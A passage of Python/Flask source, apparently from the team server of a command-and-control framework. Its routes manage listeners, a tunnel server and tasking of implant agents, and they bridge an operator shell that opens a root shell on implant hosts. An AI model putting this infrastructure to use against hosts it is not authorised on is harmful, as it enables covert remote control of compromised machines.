                    "error": "listener %r is configured in raccoon.yaml, so "
                             "removing it here would last until the next "
                             "start. Take it out of the file instead; this "
                             "control removes only what the console "
                             "created" % name}), 409
            return jsonify({"error": "nothing called %r was created here"
                                     % name}), 404
        if supervisor is not None:
            try:
                supervisor.remove(name)
            except (SupervisorError, CarrierError) as exc:
                reason = str(exc)
                if "running" in reason:
                    return jsonify({"error": reason}), 409
                logger.info("Listener remove: %s", reason)
        save_stored_listeners(
            data_dir, [entry for entry in stored
                       if entry.get("name") != name])
        specs_from(_yaml_listeners(), _store_entries())
        return jsonify({"removed": name})

    @app.route("/api/server/listeners/certificate", methods=["POST"])
    @require_auth
    def api_listener_certificate():
        """Mint a self-signed pair for an https listener, and answer its paths.

        Here and not in the listener, because the listener is standard
        library only and the standard library cannot make a certificate --
        and because a process that could write key material would be a
        listener holding a secret. Owner-readable only, under the data
        directory, and only the two paths come back.
        """
        try:
            paths = _mint_listener_certificate(data_dir)
        except Exception as exc:              # noqa: BLE001 - reported
            logger.warning("a listener certificate could not be made: %s",
                           exc)
            return jsonify({"error": "a certificate could not be made here "
                                     "(%s). Point cert_file and key_file at "
                                     "a pair you have instead."
                                     % type(exc).__name__}), 500
        return jsonify(paths)

    @app.route("/api/server/listeners/<name>/<action>", methods=["POST"])
    @require_auth
    def api_listener_action(name, action):
        """Start or stop one listener or carrier, and nothing else.

        Two verbs, matched exactly. Anything else is a 404 rather than
        something that reaches a supervisor: this route is how a panel
        button turns into a process, and the set of things it can do
        should be readable in one line.

        The name decides which supervisor is asked. A name owned by
        neither is a 404; a name owned by *both* is refused rather than
        guessed at, because then there is no "whichever owns it" and the
        button would act on something other than the row it sits on.
        """
        if action not in ("start", "stop"):
            return jsonify({"error": "the only actions are start and stop",
                            "refused": str(action)[:64]}), 404
        present = _panel_supervisors()
        if not present:
            return jsonify({"error": _NOTHING_CONFIGURED}), 409
        # Asked through `status()`, which is one of the four methods a
        # supervisor here is required to have -- `start`, `stop`,
        # `status`, `stop_all` -- and not through `.specs`, which is one
        # supervisor's internal dict.
        #
        # This read `name in sup.specs`. Both real supervisors do carry
        # that attribute, so every test passed; `tools/demo_env.py` hands
        # the panel a stand-in that forwards the four methods and does
        # not, which is deliberate there -- it has to give the panel
        # something before `--with-listeners` has built the real one. So
        # the only control the Listeners panel has answered 500 with
        # `AttributeError: 'DemoEnv' object has no attribute 'specs'`
        # under the one environment the figures are shot from, and the
        # panel's own alert() blocked the page. Seen on 2026-12-01.
        owned = [{row.get("name") for row in sup.status()} for sup in present]
        owners = [sup for sup, names in zip(present, owned) if name in names]
        if not owners:
            # 404 rather than 409: the name is the thing that is wrong,
            # and the panel tells "you typed it wrong" from "it is
            # already running" by the status code.
            return jsonify({
                "error": "nothing called %r is configured; have %s"
                         % (name, ", ".join(sorted(
                             configured for names in owned
                             for configured in names)) or "none")}), 404
        if len(owners) > 1:
            return jsonify({
                "error": "both c2.listeners and c2.gsocket_carrier configure "
                         "something called %r, so this button cannot say "
                         "which of the two it would %s. Rename one of them "
                         "and restart the team server: the panel shows a row "
                         "for each, and a control that acts on whichever "
                         "supervisor was asked first is one an operator "
                         "cannot read off the screen in front of them"
                         % (name, action)}), 409
        owner = owners[0]
        try:
            doer = owner.start if action == "start" else owner.stop
            row = doer(name)
            _remember_whether_it_should_come_back(name, action == "start")
            return jsonify(row)
        except (SupervisorError, CarrierError) as exc:
            # 409: the name is already known to be one this deployment
            # configures, so every refusal left is about the state or
            # about what the process could not do.
            reason = str(exc)
            logger.info("%s %s refused for %r: %s",
                        "Carrier" if owner is carrier_supervisor
                        else "Listener", action, name, reason)
            return jsonify({"error": reason}), 409

    # ── The tunnel (the 🔌 panel) ──
    #
    # Two objects, deliberately not one. The tunnel **server** is a
    # supervised process: start and stop are immediate and drop every
    # endpoint at once. An **endpoint** is an agent's tunnel: start and
    # stop are a task for that agent and take effect at its next check-in,
    # so the answer says pending and when to expect it. A control that
    # silently takes five minutes is the cousin of one that silently does
    # nothing, and the only defence is to display the latency.

    # What an operator sees when this deployment has no tunnel server.
    # It used to say "Add a c2.tunnel_server block to raccoon.yaml and
    # restart the team server" -- on a screen with no control that could
    # do anything, four times over. The console is the first half now and
    # the file is the other, which is the shape `_NOTHING_CONFIGURED`
    # above was given for the listeners on the same day.
    _TUNNEL_UNCONFIGURED = (
        "No tunnel server yet. Press New tunnel server to make one here "
        "-- it is kept in this server's data directory and comes back "
        "serving after a restart. One the deployment owns goes in the "
        "c2.tunnel_server block of raccoon.yaml instead, where it ships "
        "disabled because switching it on opens a listening socket. A "
        "shell port range is set in that block and nowhere else: it opens "
        "a root shell on the implant host.")

    # One tunnel server per deployment, said in the two places that have
    # to refuse a second one.
    _TUNNEL_IS_THE_DEPLOYMENTS = (
        "this deployment configures its tunnel server in the "
        "c2.tunnel_server block of raccoon.yaml, and there is one per "
        "deployment. %s here would last until the next start, so the file "
        "is where to change it; this control owns only what the console "
        "created.")

    # How long a listing is reused, and why -- the reason
    # `_LISTENER_CACHE_SECONDS` exists, for the same kind of child.
    # `TunnelSupervisor.status()` asks the child's control socket with a
    # timeout while holding the supervisor's lock, and this panel went
    # from "asked once when opened" to "polled while it is open, in every
    # tab" in this round. One second is short enough that a state change
    # shows up on the next tick and long enough that the readers collapse
    # into one ask.
    _TUNNEL_CACHE_SECONDS = 1.0
    # `gen` counts invalidations. A read asks the child while holding
    # nothing, so a GET that started before a Start can return after it
    # and write the state from *before* back into the cache -- and the
    # console then reports the opposite of what the operator just did,
    # for as long as the cache lives. The generation it started under is
    # the test for that. Found by a reviewer on 2026-12-02.
    _tunnel_listing = {"at": 0.0, "state": None, "gen": 0}

    def _tunnel_forget_the_listing():
        _tunnel_listing["state"] = None
        _tunnel_listing["gen"] += 1

    def _tunnel_status(fresh=False):
        """`status()`, at most once a second. `fresh` right after a change.

        A state this operator just caused must not be reported as its
        opposite, so start, stop and create ask for a fresh one -- the
        cache is there to absorb polling, not to outlive a button.
        """
        now = time.time()
        held = _tunnel_listing["state"]
        if fresh or held is None \
                or now - _tunnel_listing["at"] >= _TUNNEL_CACHE_SECONDS:
            generation = _tunnel_listing["gen"]
            held = tunnel_supervisor.status()
            if _tunnel_listing["gen"] == generation:
                # Nothing changed the state while this call was out. The
                # timestamp is taken now rather than before the call, so
                # the age of the answer is the age of the answer.
                _tunnel_listing["at"] = time.time()
                _tunnel_listing["state"] = held
        # A copy of what the callers mutate -- the top level, which each
        # of them pops `endpoints` off, and that list. The rows inside are
        # read and copied by `_tunnel_row`, never written.
        out = dict(held)
        out["endpoints"] = [dict(row) for row in held.get("endpoints") or []]
        return out

    # One create at a time. Two tabs pressing Create and start together
    # could both pass the `tunnel_supervisor is None` check below; the
    # second supervisor then replaced the first on the app, and the
    # first's child escaped the teardown holding the implant-facing port
    # and every build's PSK in memory. Found by a reviewer on
    # 2026-12-02.
    _tunnel_create_lock = threading.Lock()

    def _tunnel_is_removable():
        """Whether *Remove* can act, and therefore whether to offer it.

        A file in the data directory **and** the file half not owning
        this object. Both halves matter: a `c2.tunnel_server` block comes
        straight back on the next start, so removing the store under it
        would appear to work and change nothing; and a stored block the
        validator refused is still a file an operator has to be able to
        get rid of, which is the trap this closes -- Create refused
        because a file existed, Remove was not offered because the answer
        said none did, and the only way out was `rm`. Found by a reviewer
        on 2026-12-02.
        """
        if yaml_tunnel_block:
            return False
        return bool(load_stored_tunnel(data_dir, warn=False))

    def _tunnel_answer(state, **extra):
        """The shape every tunnel route answers in.

        `origin` and `stored` are what the console's server strip reads
        to know which half configured this object and therefore which of
        its controls can work.
        """
        rows = [_tunnel_row(row) for row in state.pop("endpoints", None) or []]
        answer = {
            "server": state,
            "endpoints": rows,
            "managed": bool(state.get("can_control")),
            "origin": tunnel_origin.get("origin", ""),
            "stored": _tunnel_is_removable(),
            "boot_failure": tunnel_boot_failure.get("detail", ""),
            "store_refusal": tunnel_store_refusal.get("detail", ""),
            "detail": "" if state.get("can_control")
                      else state.get("detail", ""),
        }
        answer.update(extra)
        return answer

    def _tunnel_unconfigured_answer():
        # `stored` is read off the disk here too. It used to be a literal
        # `False`, which is what made a refused store unremovable.
        refusal = tunnel_store_refusal.get("detail", "")
        return {
            "server": {"state": "unconfigured", "can_control": False,
                       "detail": _TUNNEL_UNCONFIGURED, "pid": None,
                       "endpoints": [], "sessions": []},
            "endpoints": [],
            "managed": False,
            "origin": "",
            "stored": _tunnel_is_removable(),
            "boot_failure": tunnel_boot_failure.get("detail", ""),
            "store_refusal": refusal,
            "detail": _TUNNEL_UNCONFIGURED,
        }

    @app.route("/api/server/tunnel", methods=["GET"])
    @require_auth
    def api_tunnel():
        """The tunnel server's state, and one row per endpoint.

        Operator socket only. The agent socket serves the beacon endpoint
        and the DNS tasking route and nothing else, so a beacon that
        asked for this gets the cover answer -- which matters more here
        than for most routes, because these can start and stop processes.
        """
        if tunnel_supervisor is None:
            return jsonify(_tunnel_unconfigured_answer())
        return jsonify(_tunnel_answer(_tunnel_status()))

    @app.route("/api/server/tunnel", methods=["POST"])
    @require_auth
    def api_tunnel_create():
        """Take charge of the tunnel server the operator just described.

        Validated by `tunnel_server_config` -- the same call the next
        start runs -- so what this accepts the next start accepts, and
        the refusal an operator reads is that validator's own sentence
        rather than a second opinion written here.

        What it will not write is the shell port range. That range opens a
        root shell on the implant host, its absence is the whole switch,
        and `docs/TUNNEL.md` promises a missing one is reported as the
        reason rather than fixed behind the operator's back. Asking for
        one here is refused by field name.
        """
        body = request.get_json(silent=True)
        if not isinstance(body, dict):
            return jsonify({"error": "this route takes a JSON object "
                                     "describing one tunnel server"}), 400
        with _tunnel_create_lock:
            return _create_the_tunnel_server(body)

    def _create_the_tunnel_server(body):
        """The body of the create, under `_tunnel_create_lock`."""
        nonlocal tunnel_supervisor

        if yaml_tunnel_block:
            return jsonify({"error": _TUNNEL_IS_THE_DEPLOYMENTS
                            % "A second one created"}), 409
        if load_stored_tunnel(data_dir):
            return jsonify({
                "error": "there is already one tunnel server, and a "
                         "deployment has exactly one: one implant-facing "
                         "port, one port table, one key store. Remove it "
                         "and create the one you want."}), 409

        # `enabled` on for the validator, which reads it as the switch,
        # and off in what is stored until a start succeeds -- there it
        # records whether this server was serving.
        block = {"enabled": True}
        for field in ("bind_host",):
            if body.get(field) is not None:
                block[field] = body.get(field)
        for field in ("bind_port", "socks_port_first", "socks_port_last",
                      "keepalive_seconds") + TUNNEL_SHELL_KEYS:
            if body.get(field) is not None:
                block[field] = body.get(field)
        try:
            made = tunnel_block_from({}, block, strict=True)
        except ValueError as exc:
            return jsonify({"error": str(exc)}), 400
        if made is None:                      # pragma: no cover - defensive
            return jsonify({"error": "that tunnel server was accepted and "
                                     "then could not be built, which is a "
                                     "bug in this route"}), 500

        if tunnel_supervisor is None:
            # Built here rather than at startup, which keeps the lazy
            # import honest the way `api_listener_create` does: the tunnel
            # modules are loaded by a deployment that asked for a tunnel
            # server, and an operator pressing New is that deployment
            # asking.
            from software.c2.tunnel.supervisor import TunnelSupervisor

            tunnel_supervisor = TunnelSupervisor(made, data_dir,
                                                 managed=manage_children)
            # Published, because `main()`'s teardown has to stop the
            # supervisor this server is *using* and not the one it was
            # handed at startup -- which here was None, and a tunnel child
            # outliving its team server holds the implant-facing port and
            # every build's PSK in memory.
            app.raccoon_tunnel_supervisor = tunnel_supervisor
        else:                                 # pragma: no cover - defensive
            return jsonify({"error": "this server already manages a tunnel "
                                     "server"}), 409

        stored = dict(made, enabled=False)
        start_refused = None
        if body.get("start"):
            try:
                tunnel_supervisor.start()
            except SupervisorError as exc:
                # Created, not started, and both facts go back: an
                # operator who has to free a port should not also have to
                # describe the server again.
                start_refused = ("the tunnel server was created but did not "
                                 "start: %s" % exc)
                logger.info("%s", start_refused)
            else:
                stored["enabled"] = True
        try:
            save_stored_tunnel(data_dir, stored)
        except OSError as exc:
            # The child is running by now, so a 500 here would answer
            # "failed" about a tunnel server that exists and is serving.
            # Said as what it is: created, and not remembered.
            logger.warning("the tunnel server could not be written to %s "
                           "(%s)", TUNNEL_STORE_FILE, exc)
            start_refused = ("the tunnel server was created but could not "
                             "be written to %s (%s), so it will not come "
                             "back after a restart"
                             % (TUNNEL_STORE_FILE, exc))
        _log_event("TUNNEL", "server created on %s:%d%s"
                   % (made["bind_host"], made["bind_port"],
                      " and started" if stored["enabled"] else ""))
        answer = _tunnel_answer(_tunnel_status(fresh=True))
        if start_refused:
            answer["start_refused"] = start_refused
        return jsonify(answer), 201

    @app.route("/api/server/tunnel", methods=["DELETE"])
    @require_auth
    def api_tunnel_remove():
        """Stop being responsible for a tunnel server the console created.

        Only one the console created. A `c2.tunnel_server` block would
        come straight back on the next start, and a control that appeared
        to remove it would have lied about what it did.
        """
        nonlocal tunnel_supervisor

        # The file half first, and not only when the store is empty: an
        # operator who created one in the console and later wrote a
        # `c2.tunnel_server` block has both on disk, and Remove would
        # then have taken away the file's server until the next restart.
        # Found by a reviewer on 2026-12-02.
        if yaml_tunnel_block:
            return jsonify({"error": _TUNNEL_IS_THE_DEPLOYMENTS
                            % "Removing it"}), 409
        if not load_stored_tunnel(data_dir, warn=False):
            return jsonify({"error": "no tunnel server was created "
                                     "here"}), 404
        if tunnel_supervisor is not None:
            state = _tunnel_status(fresh=True)
            if state.get("state") == "running":
                return jsonify({
                    "error": "the tunnel server is running, and removing it "
                             "would leave its child holding the "
                             "implant-facing port. Stop it first."}), 409
            tunnel_supervisor.stop_all()
        save_stored_tunnel(data_dir, {})
        tunnel_supervisor = None
        app.raccoon_tunnel_supervisor = None
        tunnel_origin["origin"] = ""
        # Both reasons go with the object they were about. Left behind,
        # the empty state carried a red "did not come up" about a server
        # that no longer exists.
        tunnel_boot_failure.pop("detail", None)
        tunnel_store_refusal.pop("detail", None)
        _tunnel_forget_the_listing()
        _log_event("TUNNEL", "server removed")
        return jsonify({"removed": True,
                        "detail": _TUNNEL_UNCONFIGURED})

    def _remember_whether_the_tunnel_should_come_back(serving):
        """Record in the store that this tunnel server was (not) serving.

        The boot pass starts what the store says was serving, so the
        store has to be told by every control that changes it. It was
        written only by a create that carried `start: true`.

        Only the console's own: `tunnel_origin` has to say `console`, or
        a configured tunnel server would gain a copy of itself in the
        data directory and taking its block out of `raccoon.yaml` would
        stop working.
        """
        if tunnel_origin.get("origin") != "console":
            return
        stored = load_stored_tunnel(data_dir, warn=False)
        if not stored or bool(stored.get("enabled")) == bool(serving):
            return
        stored["enabled"] = bool(serving)
        try:
            save_stored_tunnel(data_dir, stored)
        except OSError as exc:
            # Said, not raised: the process this is about is running or
            # stopped either way, and the control the operator pressed
            # worked. What is lost is what the next restart does.
            logger.warning("the tunnel server's state could not be written "
                           "to %s (%s), so a restart will not agree with "
                           "what is running now", TUNNEL_STORE_FILE, exc)

    @app.route("/api/server/tunnel/<action>", methods=["POST"])
    @require_auth
    def api_tunnel_action(action):
        """Start or stop the tunnel server process, and nothing else.

        Two verbs, matched exactly. Anything else is a 404 rather than
        something that reaches the supervisor: this route is how a panel
        button turns into a process, and the set of things it can do
        should be readable in one line.
        """
        if action not in ("start", "stop"):
            return jsonify({"error": "the only actions are start and stop",
                            "refused": str(action)[:64]}), 404
        if tunnel_supervisor is None:
            return jsonify({"error": _TUNNEL_UNCONFIGURED}), 409
        # Counted before the process is signalled, because afterwards
        # there is nothing left to count -- and the number is what makes
        # the sentence below true for this deployment rather than a
        # general warning.
        # The ones a stop actually drops: the child reports a row for
        # every identity it has issued a port to, and a disconnected
        # identity keeps its row on purpose. Counting those under the
        # words "connected now" overstated what a stop costs -- two rows
        # that were already gone read as "2 were connected". Found by a
        # reviewer on 2026-12-02.
        dropped = 0
        if action == "stop":
            dropped = len([row
                           for row in tunnel_supervisor.status()
                           .get("endpoints") or []
                           if row.get("state") == "connected"])
        try:
            state = (tunnel_supervisor.start() if action == "start"
                     else tunnel_supervisor.stop())
        except SupervisorError as exc:
            reason = str(exc)
            # No 404 arm here, unlike the listeners': this route names no
            # object, so there is no name to have typed wrong. Every
            # refusal is about the state.
            logger.info("Tunnel server %s refused: %s", action, reason)
            return jsonify({"error": reason}), 409
        # The listing this operator just changed. Dropped rather than
        # replaced with `state`: the answer below pops `endpoints` off it,
        # and a cache holding a popped dict would report a running server
        # with no endpoints for a second.
        _tunnel_forget_the_listing()
        # What the next restart should do with it. Only the console's
        # half: a configured tunnel server must not quietly gain a copy
        # in the store, or taking the block out of `raccoon.yaml` would
        # stop working. Without this, a server started from the console
        # did not come back and one deliberately stopped came back
        # anyway -- the two holes a reviewer found in the listener
        # console on the same day, repeated here.
        _remember_whether_the_tunnel_should_come_back(action == "start")
        if action == "start":
            # The reason it did not come up at boot is about a start that
            # has now succeeded. Left behind, the strip drew "serving"
            # and, under it, a red "did not come up".
            tunnel_boot_failure.pop("detail", None)
        rows = [_tunnel_row(row) for row in state.pop("endpoints", None) or []]
        if action == "stop" and not dropped:
            # The commonest case once stopping became a console action
            # rather than something found by going looking: a server with
            # nothing dialled in. "That dropped every endpoint at once: 0
            # were connected" reads as a panel that cannot count.
            detail = ("the tunnel server is stopped. No endpoint was "
                      "connected to it.")
        elif action == "stop":
            detail = (
                "the tunnel server is stopped. That dropped every endpoint "
                "at once: %d %s connected. Each one needs `tunnel start` "
                "tasked to its agent again, which takes effect at that "
                "agent's next check-in."
                % (dropped, "was" if dropped == 1 else "were"))
        else:
            detail = (
                "the tunnel server is running. Endpoints are not started "
                "from here: each one dials in by itself once its agent has "
                "been tasked `tunnel start`.")
        logged = "server %s" % action
        if action == "stop":
            # Only where it happened: "start (0 endpoints dropped)" reads
            # like a bug in the line that reports it.
            logged += " (%d endpoint%s dropped)" % (
                dropped, "" if dropped == 1 else "s")
        _log_event("TUNNEL", logged)
        return jsonify({
            "server": state,
            "endpoints": rows,
            # Immediate, and said in the same word the endpoint route
            # uses for the opposite case, so a panel can branch on it.
            "pending": False,
            "dropped": dropped,
            "detail": detail,
        })

    @app.route("/api/server/tunnel/endpoint/<identity>/<action>",
               methods=["POST"])
    @require_auth
    def api_tunnel_endpoint_action(identity, action):
        """Queue `tunnel start` or `tunnel stop` for one endpoint's agent.

        Nothing here touches the tunnel server process. An endpoint is
        the implant's side of a tunnel, so the only way to start or stop
        one is to task the agent that runs it -- which happens at its next
        check-in, up to a whole interval away. The answer says so, with
        the expected time, and so does the row.

        404 when the identity is unknown and 409 when it is fine and the
        state is not, which is the split `api_listener_action` makes: a
        panel can then tell "you typed it wrong" from "it is not running".
        """
        if action not in ("start", "stop"):
            return jsonify({"error": "the only actions are start and stop",
                            "refused": str(action)[:64]}), 404
        if tunnel_supervisor is None:
            return jsonify({"error": _TUNNEL_UNCONFIGURED}), 409
        state = tunnel_supervisor.status()
        if state.get("state") != "running":
            return jsonify({"error":
                            "the tunnel server is not running (%s), so it "
                            "has no endpoints to start or stop"
                            % (state.get("detail")
                               or state.get("state"))}), 409
        rows = {row.get("identity"): row
                for row in state.get("endpoints") or []}
        row = rows.get(identity)
        if row is None:
            known = ", ".join(sorted(name for name in rows if name))
            return jsonify({"error":
                            "no endpoint called %r is connected to this "
                            "tunnel server; have %s"
                            % (identity, known or "none")}), 404
        agent = _agent_for_implant(row.get("implant_id"))
        if agent is None:
            return jsonify({"error":
                            "endpoint %r is not linked to a fleet agent, so "
                            "there is nothing to task. It was started "
                            "without a beacon above it -- from a systemd "
                            "unit -- and has to be started and stopped "
                            "there." % identity}), 409

        task = {
            "id": str(uuid.uuid4())[:8],
            "cmd": "tunnel",
            "args": action,
            "data": "",
            "timeout": 300,
            "lane": "operator",
            "queued": _now(),
            "status": "pending",
        }
        task_queues.setdefault(agent, []).append(task)
        history.setdefault(agent, []).append({
            "task_id": task["id"],
            "cmd": task["cmd"],
            "args": task["args"],
            "lane": task["lane"],
            "timestamp": task["queued"],
            "status": "pending",
            "output": None,
        })
        interval, seconds, expected = _tunnel_expected(agent)
        _log_event("TUNNEL", "endpoint %s: tunnel %s queued for %s "
                   "(task_id=%s, expected ~%s)"
                   % (identity, action, agent, task["id"], expected),
                   agent_id=agent)
        return jsonify({
            "identity": identity,
            "agent": agent,
            "action": action,
            "task_id": task["id"],
            "pending": True,
            "interval": interval,
            "expected": expected,
            "expected_seconds": seconds,
            "detail": ("tunnel %s is queued for %s. It takes effect at the "
                       "next check-in, expected about %s -- %s checks in "
                       "every %ds -- and the row stays pending until the "
                       "agent confirms."
                       % (action, agent, expected, agent, interval)),
        })

    # ── The operator shell ──
    #
    # Five routes the header's terminal view talks to. They queue the two
    # tunnel tasks, bridge the browser to the shell port, and report a
    # state that never claims more than it knows.

    opshell_owned_path = data_dir / _OPSHELL_OWNED
    opshell_target_path = data_dir / _OPSHELL_TARGET
    # The claim is built once and kept; a damaged record is remembered as a
    # reason rather than retried on every request.
    _opshell = {"claims": None, "record_error": ""}

    def opshell_claims():
        """The claim store, or None when its record could not be read.

        `opshell.Claims` raises on a damaged or unreadable record, and that
        is deliberate: reading it as "owns nothing" would silently drop
        every stop this server owes. But a team server that refuses to boot
        because a scratch file was corrupted is the wrong trade -- so the
        failure is caught here, once, and surfaces in the view's state as
        `channel: unknown` with a reason the operator can act on.
        """
        if _opshell["claims"] is None and not _opshell["record_error"]:
            try:
                _opshell["claims"] = opshell.Claims(opshell_owned_path)
            except opshell.OwnershipRecordError as exc:
                _opshell["record_error"] = (
                    "the operator shell's ownership record could not be "
                    "read (%s), so a channel may be open on a device this "
                    "server can no longer name; move the file aside to "
                    "clear this" % exc)
                logger.error("opshell: %s", _opshell["record_error"])
        return _opshell["claims"]

    def _named(value) -> str:
        # The request body and the hand-editable designation file can both
        # hold a non-string; either one names nothing rather than crashing.
        return value.strip() if isinstance(value, str) else ""

    def opshell_target():
        try:
            with open(opshell_target_path) as handle:
                designation = json.load(handle)
        except (OSError, ValueError):
            return None
        if not isinstance(designation, dict):
            return None
        named = _named(designation.get("agent"))
        if "id" in designation:
            # The device, not the name: fleet names are reused when a
            # restart that no save recorded rewinds the counter, so the
            # name on file may now belong to a different host.
            implant = designation["id"]
            # An id that is not a usable string is an id that matches
            # nothing -- not "no id", which would make damaging the file a
            # way past the check below. `opshell_remember` must write only
            # ids this accepts.
            if isinstance(implant, str) and implant:
                fleet = list(agents.items())
                for name, entry in fleet:
                    if name == named and entry.get("id") == implant:
                        return name
                for name, entry in fleet:
                    if entry.get("id") == implant:
                        return name
            # The device is not here. Its name is still the answer unless
            # another device holds it: `/state` says "unknown, no longer
            # in the fleet" about a name, and has nothing to say about
            # nothing.
            return named if named and named not in agents else None
        # Written before the id was recorded; upgraded by the next open,
        # never here, because this is read by a GET that is polled.
        return named or None

    def opshell_remember(agent_name: str):
        """Persist the designation, so the glyph opens onto the same host.

        Separate from the ownership record on purpose: that one answers
        "whose channel do we owe a stop for", this one answers "which host
        did the operator point this view at", and conflating them would
        make forgetting a channel forget the designation too.
        """
        # 0600, like its sibling. A hostname is not a secret, but "which
        # host is the operator working on" does not belong to everyone with
        # a login, and one of the two files being laxer than the other
        # invites someone to relax the other to match.
        designation = {"agent": agent_name}
        # The id travels with the name: names are reused, the id is the
        # host's. Missing when the agent left the fleet since the open.
        # Usable means what `opshell_target()` accepts -- a non-empty
        # string -- and the two must agree: an id written here that the
        # reader refuses would make the designation dead on arrival.
        implant = (agents.get(agent_name) or {}).get("id")
        if isinstance(implant, str) and implant:
            designation["id"] = implant
        tmp = opshell_target_path.with_suffix(".tmp")
        handle = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        with os.fdopen(handle, "w") as out:
            json.dump(designation, out)
        os.replace(tmp, opshell_target_path)

    def opshell_queue(agent_name: str, action: str):
        """Queue `tunnel <action>` and write the audit line for it.

        `opshell.queue_tunnel` deliberately does not log: `_log_event`
        lives here and calling it from that module would close an import
        cycle. So the route is where an operator's action becomes findable
        afterwards, the way `api_create_task` makes one findable.
        """
        task = opshell.queue_tunnel(agent_name, action, task_queues,
                                    history, _now())
        _log_event("TASK", "cmd=tunnel args=%s task_id=%s (operator shell)"
                   % (action, task["id"]), agent_id=agent_name)
        return task

    def opshell_state(session_id=None):
        """What the view renders. Four states, and no fifth that lies."""
        claims = opshell_claims()
        target = opshell_target()
        reason = _opshell["record_error"]
        out = {
            "target": target,
            "candidates": sorted(agents),
            "state": "idle",
            "sessions": 0,
            "host": "",
            "user": "",
            "root": False,
            # What a session on that host does about the operator's own
            # command history, as the endpoint reported it when it
            # connected: "off", "weak", or "" for a view that has not
            # been told. Empty is not the weaker guard: "weak" is a
            # measured fact about a host that answered, and "" is this
            # view having nothing to say, which is what the page shows
            # when there is no row to read.
            "history": "",
            "history_detail": "",
            "recording": False,
            "transcript_dir": None,
            "channel": "unknown" if _opshell["record_error"] else "closed",
            # None, not the default pair: nothing has a geometry while
            # nothing is open, and the default is what the *next* session
            # would be given. Reported as "the geometry" it read as a fact
            # about the device, and was honest only because the view sent
            # back the same numbers it had just been handed.
            "geometry": None,
            "expected_checkin": None,
            "reason": reason,
        }
        def _blind(why):
            """An early answer that still reports a channel it can see.

            The first version returned `idle` here, before it had looked at
            the agent's own report -- so a supervisor removed under a live
            channel, or a port range taken out of the configuration, made
            the view say nothing was running while a child was.
            """
            out["reason"] = reason or why
            if not target:
                return out
            if _opshell_agent_reports_tunnel(target):
                out["channel"] = "open"
                out["state"] = "live"
                return out
            # A task outstanding is a channel on its way, which this path
            # used to call `idle`: a start queued before the port range was
            # taken out of the configuration read as "nothing happening"
            # while a child was coming up.
            waiting = _tunnel_pending(target)
            if waiting is not None:
                action_now = (waiting.get("args") or "").strip() or "start"
                out["state"] = "closing" if action_now == "stop" else "waiting"
            return out

        if tunnel_supervisor is None:
            return _blind(_TUNNEL_UNCONFIGURED)
        row, state = _opshell_endpoint_row(tunnel_supervisor, target)
        if state.get("shell_port_first") is None:
            return _blind(
                "the tunnel server has no shell port range configured, so "
                "it opens no shell port: set shell_port_first and "
                "shell_port_last in the tunnel server's block")
        # `shell_transcripts`, which is what `TunnelSupervisor.status()`
        # reports. `shell_transcript_dir` is the *config* key it reads to
        # build it, and asking the status for that name returned None every
        # time -- so the Closed state named a transcript directory that was
        # always absent, while the strip badged "recording" from a field
        # that is real. Invisible because the fixture had invented the same
        # wrong name: a typo checked against a typo, for the third time on
        # this branch.
        out["transcript_dir"] = state.get("shell_transcripts") or None
        # The pair a live session actually sent, when there is one. The
        # default below is what the *next* session would get, and reporting
        # that as "the geometry" was honest only by coincidence: the view
        # happened to send back the same numbers it had been given.
        mine = opshell_bridges.get(session_id) if session_id else None
        if mine is None:
            # No session named, or one that is not streaming: any live
            # bridge is still a better answer than the default, but the
            # caller's own comes first. Taking the first of the dict
            # returned another tab's pty for a caller that named its own.
            others = [b for b in list(opshell_bridges.values())
                      if b is not None]
            mine = others[0] if others else None
        if mine is not None:
            out["geometry"] = list(mine.geometry)
        if target is None:
            return out
        if target not in agents:
            # Not "closed": nothing here has seen the channel go down. The
            # agent leaving the fleet says nothing about the child process
            # on it, and this view's rule is that it never reports a state
            # it has not got.
            out["channel"] = "unknown"
            out["reason"] = reason or (
                "%s is no longer in the fleet" % target)
            return out

        out["expected_checkin"] = opshell.expected_checkin(
            agents.get(target) or {}, time.time())
        # A device that has gone two of its own intervals past due cannot
        # speak for its channel any more, and every conclusion below is
        # drawn from its last report. Measured before this: an agent two
        # hours overdue, still in the fleet, came back `state: live,
        # channel: open` -- a positive claim about a device nothing had
        # heard from, with the overdue number computed and rendered only in
        # the waiting state. The operator's close then queued a stop that
        # could never be delivered.
        overdue = opshell.report_is_overdue(agents.get(target) or {},
                                           time.time())
        if claims is not None:
            out["sessions"] = claims.sessions(target)
        # No `owned` local: it was computed here and never read, and a dead
        # name beside a rule this delicate invites someone to use it for
        # the wrong question. `decide_stop` asks `claims.raised`, which is
        # the question that decides a stop.

        if overdue:
            # The silence, not the lateness. The first version printed
            # `-expected_checkin`, which is seconds *past due*, under the
            # words "has not checked in for" -- so 7200 s of silence on a
            # 300 s interval was reported as 6900, one whole interval out,
            # and the documentation describes it as the silence.
            seen = (agents.get(target) or {}).get("_last_seen_ts")
            silent = time.time() - seen if isinstance(seen, (int, float)) \
                and not isinstance(seen, bool) else None
            out["channel"] = "unknown"
            out["reason"] = reason or (
                "%s has not checked in for %s, so nothing here can speak "
                "for its channel. A shutdown cannot be delivered to a "
                "device that is not calling home."
                % (target, "%d seconds" % silent if silent is not None
                   else "a while"))
            if claims is not None:
                out["sessions"] = claims.sessions(target)
            # And it does not return: a queued start still has to read as
            # `waiting`, or the operator sees nothing happen after the
            # click and presses the button again, taking a fresh claim each
            # time. Only the channel and the reason are the overdue
            # device's to decide; what this view has *asked for* is still
            # true, and `reason` is held so the branches below cannot
            # overwrite it.
            reason = out["reason"]
            overdue_channel = True
        else:
            overdue_channel = False

        pending = _tunnel_pending(target)
        last = _opshell_last_tunnel(target)
        refusal = _tunnel_refusal(target)
        if refusal:
            out["reason"] = reason or refusal

        if row is not None:
            out["host"] = row.get("hostname") or ""
            out["user"] = row.get("user") or ""
            out["root"] = row.get("user") == "root"
            # Beside `user` and `root`, and inside this branch for the
            # same reason: it is the endpoint's own answer about its own
            # host, and a row is the only thing here that carries one. A
            # relay built before the field says nothing, and `or ""` is
            # that -- never a guard this view made up.
            out["history"] = row.get("history") or ""
            out["history_detail"] = row.get("history_detail") or ""
            out["recording"] = bool(row.get("shell_recording"))
            out["channel"] = "open"
        elif _opshell_agent_reports_tunnel(target) and \
                not _opshell_report_is_stale_for(target, last):
            # The agent says its child is running even though the relay has
            # no row for it. Open, and stoppable -- see
            # `_opshell_agent_reports_tunnel`. Unless that report predates
            # the answer to the last task, in which case it describes a
            # child the task has already dealt with.
            out["channel"] = "open"
        elif not _opshell["record_error"]:
